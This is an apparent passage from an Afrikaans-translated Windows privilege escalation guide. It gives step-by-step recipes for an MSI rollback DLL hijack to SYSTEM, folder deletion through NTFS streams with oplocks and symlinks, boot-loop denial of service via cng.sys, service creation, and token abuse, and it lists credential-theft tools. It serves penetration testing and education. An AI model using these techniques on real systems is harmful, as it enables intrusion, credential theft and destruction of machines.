Microsoft het die pad reggestel deur te voorkom dat `CMsiTransaction::SetEEUIDirectoryAndFilter` `ScheduleFileOrFolderDelete` aanroep wanneer die nuwe kenmerkhek geaktiveer is. Die COM-aanroep kan steeds sukses teruggee, maar plaas nie meer die aanvaller-beheerde pad in `TempPackages` nie. Pas die Windows-sekuriteitsopdaterings van April 2025 toe, eerder as om ’n suksesvolle metodeterugke waarde as ’n pleistertoets te gebruik.<sup>[[41]](#references)[[42]](#references)</sup>

Die opgesomde tegniek is soos volg:

1. **Fase 1 – Voorbereiding vir die kaping (laat `C:\Config.Msi` leeg)**

- Stap 1: Installeer die MSI
    - Skep ’n `.msi` wat ’n onskadelike lêer (bv. `dummy.txt`) in ’n skryfbare vouer (`TARGETDIR`) installeer.
    - Merk die installeerder as **"UAC-voldoende"**, sodat ’n **nie-administrateurgebruiker** dit kan laat loop.
    - Hou ’n **handvatsel** na die lêer oop ná installasie.

- Stap 2: Begin die deïnstallering
    - Deïnstalleer dieselfde `.msi`.
    - Die deïnstalleringsproses begin lêers na `C:\Config.Msi` skuif en hulle na `.rbf`-lêers hernoem (terugrolrugsteune).
    - **Peil die oop lêerhandvatsel** met `GetFinalPathNameByHandle` om vas te stel wanneer die lêer `C:\Config.Msi\<random>.rbf` word.

- Stap 3: Pasgemaakte sinchronisering
    - Die `.msi` bevat ’n **pasgemaakte deïnstalleringsaksie (`SyncOnRbfWritten`)** wat:
        - Aandui wanneer `.rbf` geskryf is.
        - Daarna op ’n ander gebeurtenis **wag** voordat die deïnstallering voortgaan.

- Stap 4: Blokkeer die verwydering van `.rbf`
    - Wanneer die sein ontvang word, **maak die `.rbf`-lêer oop** sonder `FILE_SHARE_DELETE` — dit **verhoed dat dit verwyder word**.
    - **Stuur dan ’n sein terug** sodat die deïnstallering kan klaarmaak.
    - Windows Installer slaag nie daarin om die `.rbf` te verwyder nie, en omdat dit nie al die inhoud kan verwyder nie, word **`C:\Config.Msi` nie verwyder nie**.

- Stap 5: Verwyder `.rbf` handmatig
    - Jy (die aanvaller) verwyder die `.rbf`-lêer handmatig.
    - Nou is **`C:\Config.Msi` leeg**, gereed om gekaap te word.

> Op hierdie punt, **aktiveer die kwesbaarheid wat arbitrêre vouers op SYSTEM-vlak verwyder** om `C:\Config.Msi` te verwyder.

2. **Fase 2 – Vervang terugrolskripte met kwaadwillige skripte**

- Stap 6: Skep `C:\Config.Msi` weer met swak ACL’s
    - Skep self die vouer `C:\Config.Msi` weer.
    - Stel **swak DACL's** (bv., Everyone:F) in, en **hou 'n handvatsel oop** met `WRITE_DAC`.

- Stap 7: Voer nog 'n installasie uit
    - Installeer die `.msi` weer, met:
        - `TARGETDIR`: Skryfbare ligging.
        - `ERROROUT`: 'n Veranderlike wat 'n gedwonge mislukking veroorsaak.
    - Hierdie installasie sal gebruik word om weer **terugdraai** te aktiveer, wat `.rbs` en `.rbf` lees.

- Stap 8: Monitor vir `.rbs`
    - Gebruik `ReadDirectoryChangesW` om `C:\Config.Msi` te monitor totdat 'n nuwe `.rbs` verskyn.
    - Vang die lêernaam vas.

- Stap 9: Sinkroniseer voor terugdraai
    - Die `.msi` bevat 'n **pasgemaakte installasie-aksie (`SyncBeforeRollback`)** wat:
        - 'n Gebeurtenis aandui wanneer die `.rbs` geskep word.
        - Dan **wag** voordat dit voortgaan.

- Stap 10: Pas swak ACL weer toe
    - Nadat die gebeurtenis `.rbs created` ontvang is:
        - Die Windows Installer **pas sterk ACL's weer toe** op `C:\Config.Msi`.
        - Maar aangesien jy steeds 'n handvatsel met `WRITE_DAC` het, kan jy weer **swak ACL's toepas** .

> ACL's word **slegs afgedwing wanneer 'n handvatsel oopgemaak word**, dus kan jy steeds na die vouer skryf.

- Stap 11: Plaas vals `.rbs` en `.rbf` neer
    - Oorskryf die `.rbs`-lêer met 'n **vals terugdraaiskrip** wat Windows opdrag gee om:
        - Jou `.rbf`-lêer (kwaadwillige DLL) na 'n **bevoorregte ligging** terug te plaas (bv., `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Plaas jou vals `.rbf` neer wat 'n **kwaadwillige DLL-loonvrag op SYSTEM-vlak** bevat.

- Stap 12: Aktiveer die terugdraai
    - Sein die sinkroniseringsgebeurtenis sodat die installeerder voortgaan.
    - ’n **tipe 19-pasgemaakte aksie (`ErrorOut`)** is ingestel om die installasie op ’n bekende punt **doelbewus te laat misluk** .
    - Dit laat **terugdraai begin**.

- Stap 13: SYSTEM installeer jou DLL
    - Windows Installer:
        - Lees jou kwaadwillige `.rbs`.
        - Kopieer jou `.rbf`-DLL na die teikenligging.
    - Jy het nou jou **kwaadwillige DLL in ’n pad wat deur SYSTEM gelaai word**.

- Laaste stap: Voer SYSTEM-kode uit
    - Begin ’n vertroude **outomaties verhoogde binêre lêer** (bv. `osk.exe`) wat die DLL laai wat jy gekaap het.
    - **Boom**: Jou kode word **as SYSTEM** uitgevoer.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Van willekeurige lêeruitvee/-verskuif/-hernoem na SYSTEM-EoP

Die hooftegniek met MSI-terugdraai (die vorige een) veronderstel dat jy ’n **hele vouer** (bv. `C:\Config.Msi`) kan uitvee. Maar wat as jou kwesbaarheid slegs **willekeurige lêers kan uitvee** ?

Jy kan **NTFS-internals** uitbuit: elke vouer het ’n versteekte alternatiewe datastroom genaamd:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Hierdie stroom stoor die **indeksmetadata** van die vouer.

As jy dus die **`::$INDEX_ALLOCATION`-stroom** van ’n vouer **verwyder NTFS die hele vouer** van die lêerstelsel.

Jy kan dit met standaard-API’s vir lêeruitvee doen, soos:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Al roep jy ’n API vir die uitvee van ’n *lêer* aan, **vee dit die vouer self uit**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Van die uitvee van vouerinhoud na SYSTEM-EoP
Wat as jou primitief jou nie toelaat om willekeurige lêers/vouers te verwyder nie, maar dit **wel toelaat om die inhoud van ’n aanvallerbeheerde vouer te verwyder**?

1. Stap 1: Stel ’n lokvouer en -lêer op
- Skep: `C:\temp\folder1`
- Daarbinne: `C:\temp\folder1\file1.txt`

2. Stap 2: Plaas ’n **oplock** op `file1.txt`
- Die oplock **pouseer uitvoering** wanneer ’n bevoorregte proses probeer om `file1.txt` uit te vee.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Stap 3: Aktiveer die SYSTEM-proses (bv. `SilentCleanup`)
- Hierdie proses skandeer vouers (bv. `%TEMP%`) en probeer om die inhoud daarvan te verwyder.
- Wanneer dit by `file1.txt` kom, **aktiveer die oplock** en gee beheer aan jou terugroepfunksie oor.

4. Stap 4: Binne die oplock-terugroepfunksie – herlei die verwydering

- Opsie A: Skuif `file1.txt` elders heen
    - Dit maak `folder1` leeg sonder om die oplock te verbreek.
    - Moenie `file1.txt` direk verwyder nie — dit sal die oplock voortydig vrystel.

- Opsie B: Skakel `folder1` om in ’n **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opsie C: Skep ’n **simboliese skakel** in `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Dit teiken die interne NTFS-stroom wat vouermetadata stoor — die verwydering daarvan verwyder die vouer.

5. Stap 5: Stel die oplock vry
- Die SYSTEM-proses gaan voort en probeer om `file1.txt` te verwyder.
- Maar nou, weens die junction + simboliese skakel, verwyder dit eintlik:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Resultaat**: `C:\Config.Msi` word deur SYSTEM verwyder.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Van die skep van ’n arbitrêre vouer tot permanente diensweiering

Buit ’n primitief uit waarmee jy **’n arbitrêre vouer as SYSTEM/admin kan skep** — selfs al **kan jy nie lêers skryf nie** of **swak toestemmings instel nie**.

Skep ’n **vouer** (nie ’n lêer nie) met die naam van ’n **kritieke Windows-bestuurder**, bv.:
```
C:\Windows\System32\cng.sys
```

- Hierdie pad stem normaalweg ooreen met die kernmodusbestuurder `cng.sys`.
- As jy dit **vooraf as ’n vouer skep**, kan Windows nie die werklike bestuurder tydens selflaai laai nie.
- Dan probeer Windows om `cng.sys` tydens selflaai te laai.
- Dit sien die vouer, **kan nie die werklike bestuurder vind nie** en **stort ineen of staak die selflaai**.
- Daar is **geen terugvalopsie** en **geen herstel** sonder ingryping van buite nie (bv. selflaaiherstel of skyftoegang).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Van bevoorregte log-/rugsteunpaaie + OM-simboliese skakels tot die arbitrêre oorskryf van lêers / selflaai-diensweiering

Wanneer ’n **bevoorregte diens** logs/uitvoere skryf na ’n pad wat uit ’n **skryfbare konfigurasie** gelees is, herlei daardie pad met **Object Manager-simboliese skakels + NTFS-koppelpunte** om die bevoorregte skryfbewerking in ’n arbitrêre oorskrywing te omskep (selfs **sonder** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Vereistes**
- Die konfigurasielêer wat die teikenpad stoor, is skryfbaar deur die aanvaller (bv. `%ProgramData%\...\.ini`).
- Vermoë om ’n koppelingspunt na `\RPC Control` en ’n OM-lêersimboliese skakel te skep (James Forshaw se [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- ’n Bevoorregte bewerking wat na daardie pad skryf (logboek, uitvoer, verslag).

**Voorbeeldketting**
1. Lees die konfigurasie om die bevoorregte logboekbestemming te bepaal, bv. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` in `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Herlei die pad sonder administrateurregte:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Wag dat die bevoorregte komponent die logboek skryf (bv. ’n administrateur aktiveer “toets-SMS stuur”). Die skryfbewerking beland nou in `C:\Windows\System32\cng.sys`.
4. Ondersoek die oorskryfde teiken (met ’n heksadesimale/PE-ontleder) om korrupsie te bevestig; ’n herlaai dwing Windows om die aangepaste bestuurderpad te laai → **opstartlus-DoS**. Dit geld ook vir enige beskermde lêer wat ’n bevoorregte diens vir skryf sal oopmaak.

> `cng.sys` word gewoonlik vanaf `C:\Windows\System32\drivers\cng.sys` gelaai, maar as daar ’n kopie in `C:\Windows\System32\cng.sys` bestaan, kan dit eerste probeer word, wat dit ’n betroubare DoS-teiken vir korrupte data maak.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Van hoë integriteit na System**

### <span class="translation-source-anchor" id="new-service"></span>**Nuwe diens**

As jy reeds in ’n proses met hoë integriteit werk, kan die **pad na SYSTEM** maklik wees: **skep en voer bloot ’n nuwe diens uit**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Wanneer jy ’n diensbinêr skep, maak seker dat dit ’n geldige diens is, of dat die binêr die nodige handelinge vinnig uitvoer, aangesien dit binne 20 sekondes beëindig sal word as dit nie ’n geldige diens is nie.

### AlwaysInstallElevated

Vanuit ’n proses met hoë integriteit kan jy probeer om **die AlwaysInstallElevated-registerinskrywings te aktiveer** en ’n omgekeerde dop met ’n _**.msi**_ -omhulsel **te installeer** .\
[Meer inligting oor die betrokke registersleutels en hoe om ’n _.msi_ -pakket te installeer, is hier.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Hoë integriteit + SeImpersonate-regte na System

**Jy kan** [**die kode hier vind**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Van SeDebug + SeImpersonate na volle tokenregte

As jy daardie tokenregte het (jy sal dit waarskynlik in ’n proses met reeds hoë integriteit aantref), sal jy met die SeDebug-reg kan **byna enige proses oopmaak** (behalwe beskermde prosesse), **kopieer die token** van die proses, en skep ’n **willekeurige proses met daardie token**.\
Met hierdie tegniek word gewoonlik **enige proses gekies wat as SYSTEM loop en al die tokenregte het** (_ja, jy kan SYSTEM-prosesse vind wat nie al die tokenregte het nie_).\
**Jy kan ’n** [**voorbeeld van kode wat die voorgestelde tegniek uitvoer hier vind**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Genoemde pype**

Hierdie tegniek word deur meterpreter gebruik om in `getsystem` te eskaleer. Die tegniek bestaan daaruit om **'n pyp te skep en dan 'n diens te skep/misbruik om na daardie pyp te skryf**. Dan sal die **bediener** wat die pyp geskep het met die **`SeImpersonate`** -reg privilege **die token kan naboots** van die pypkliënt (die diens), en sodoende SYSTEM-regte verkry.\
As jy [**meer oor benoemde pype wil leer, moet jy dit lees**](#named-pipe-client-impersonation).\
As jy 'n voorbeeld wil lees van [**hoe om met benoemde pype van hoë integriteit na System oor te skakel, moet jy dit lees**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>DLL-kaping

As jy daarin slaag om 'n DLL te **kaap** wat deur 'n **proses** wat as **SYSTEM** loop, **gelaai** word, sal jy willekeurige kode met daardie regte kan uitvoer. Daarom is DLL-kaping ook nuttig vir hierdie soort regte-eskalasie, en boonop is dit **baie makliker om vanaf 'n proses met hoë integriteit te doen** , aangesien dit **skryftoestemmings** het op die vouers wat gebruik word om DLL's te laai.\
**Jy kan** [**hier meer oor Dll-kaping leer**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Van Administrator of Network Service na System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Van LOCAL SERVICE of NETWORK SERVICE na volle regte

**Lees:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Meer hulp

[Statiese impacket-binêre lêers](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Nuttige gereedskap

**Beste hulpmiddel om plaaslike Windows-regte-eskalasievektore te soek:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Kontroleer vir verkeerde konfigurasies en sensitiewe lêers (**[**kyk hier**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Bespeur.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Kyk vir moontlike verkeerde konfigurasies en versamel inligting (**[**kyk hier**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Kontroleer vir verkeerde konfigurasies**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Dit onttrek gestoorde sessie-inligting uit PuTTY, WinSCP, SuperPuTTY, FileZilla en RDP. Gebruik -Thorough plaaslik.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Onttrek geloofsbriewe uit Credential Manager. Bespeur.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Spuit versamelde wagwoorde oor die domein uit**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh is ’n PowerShell ADIDNS/LLMNR/mDNS-spoofing- en man-in-die-middel-instrument.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Basiese Windows-enumerasie vir voorregverhoging**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Soek na bekende kwesbaarhede vir voorregverhoging (VEROUDERD; gebruik Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Plaaslike kontroles **(Administrateurregte benodig)**

**Voer uit**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Soek na bekende kwesbaarhede vir voorregverhoging (moet met VisualStudio saamgestel word) ([**vooraf saamgestel**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Deursoek die gasheer vir wanopstellings (meer ’n hulpmiddel om inligting in te samel as een vir voorregte-eskalasie) (moet saamgestel word) ([**vooraf saamgestel**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Onttrek aanmeldbewyse uit baie sagteware (vooraf saamgestelde exe op GitHub)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- Oordrag van PowerUp na C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Kontroleer vir verkeerde konfigurasies (uitvoerbare lêer vooraf saamgestel op GitHub). Nie aanbeveel nie. Dit werk nie goed in Win10 nie.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Kontroleer vir moontlike verkeerde konfigurasies (exe vanaf Python). Nie aanbeveel nie. Dit werk nie goed in Win10 nie.

**Vlermuis**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Hulpmiddel wat op grond van hierdie plasing geskep is (dit het nie accesschk nodig om behoorlik te werk nie, maar kan dit gebruik).

**Plaaslik**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Lees die uitvoer van **systeminfo** en beveel werkende uitbuitings aan (plaaslike Python)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Lees die uitvoer van **systeminfo** en beveel werkende uitbuitings aan (plaaslike Python)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Jy moet die projek saamstel met die korrekte weergawe van .NET ([sien dit](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Om die geïnstalleerde weergawe van .NET op die slagoffer se gasheer te sien, kan jy die volgende doen:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Grondbeginsels van voorregverhoging in Windows](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Voorregte verhoog deur swak vouertoestemmings uit te buit](http://www.greyhathacker.net/?p=738)
- [3] [Voorregverhoging in Windows – ’n opsommingsblad](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Werkswinkel vir plaaslike Windows-/Linux-voorregte-eskalasie](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Windows-aanvalle: AT is die nuwe swart (Rob Fuller en Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Voorregte-eskalasie - Windows - Volledige OSCP-gids](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - Voorregte-eskalasie - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Gids vir Windows-voorregte-eskalasie](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Kontrolelys vir Windows-voorregte-eskalasie](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Windows-voorregte-eskalasie](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Metodes vir Windows-voorregte-eskalasie vir penetrasietoetsers](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: uitvissing via SMTP met ’n Word VBA-makro → hMailServer-geloofsbriefdekripsie → Veeam CVE-2023-27532 na SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: formateringsstring-lek + stapel-BOF → VirtualAlloc-ROP (RCE) en kerntoken-diefstal](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – Op soek na die Silver Fox: kat en muis in die skaduwees van die kern](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – Kwetsbaarheid in ’n SCADA-stelsel se bevoorregte lêerstelsel](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Toetsnutsgoed vir simboliese skakels – gebruik van CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [’n Skakel na die verlede: misbruik van simboliese skakels in Windows](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Rus in vrede, RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn-BOF (Cobalt Strike-BOF-poort)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js-vertroue wat misplaas word: gevaarlike module-resolusie in Windows](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Node.js-modules: laai vanaf `node_modules`-vouers](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [Prosesmonitor (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - C/C++-kontrolelysuitdagings, opgelos](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - RtlQueryRegistryValues-funksie](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [PowerShell-galery - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [sekuriteitsone - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - Kaping-van-diensbinêre-lêers](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own met Microslop: Koppel CLDFLT- en DirectX-kernellopetoestande vir Windows-LPE](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [Een I/O Ring om hulle almal te regeer: ’n Volledige lees-/skryf-uitbuitingsprimitief op Windows 11](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [Misbruik van arbitrêre lêerskrapings om voorregte te verhoog en ander handige truuks](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - FilesystemEoPs-uitbuitingskode](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – WSUS-aanvalle Deel 2: CVE-2020-1013, ’n plaaslike voorregteverhoging-eendagfout in Windows 10](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: Verkenning van Credential Manager en Windows Vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - CVE-2019-1388-bewys van konsep](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Kerberos-hulpbron-gebaseerde beperkte delegering: Wanneer ’n beeldverandering tot ’n voorregteverhoging lei](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com - Onttrekking van SSH-private sleutels uit die Windows 10 SSH-agent](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – Verander ondernemingsopdateringsbedieners in agterdeur-fabrieke (0_o) – Deel 1](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – Verander ondernemingsopdateringsbedieners in agterdeur-fabrieke (0_o) – Deel 2](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NieWSUSVerdag](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence - Voorregteverhoging deur die verwydering van die Microsoft Windows Installer-lêergids](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Microsoft-sekuriteitsreaksiesentrum - CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec - Total Recall: Volg jou stappe terug na NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group - advies oor voorregte-eskalasie via Windows MIDI Services-gedeeldegeheue-afsetwaardes](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB: Eloquia - vervanging van ’n geslote .NET-diensuitvoerbare lêer](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
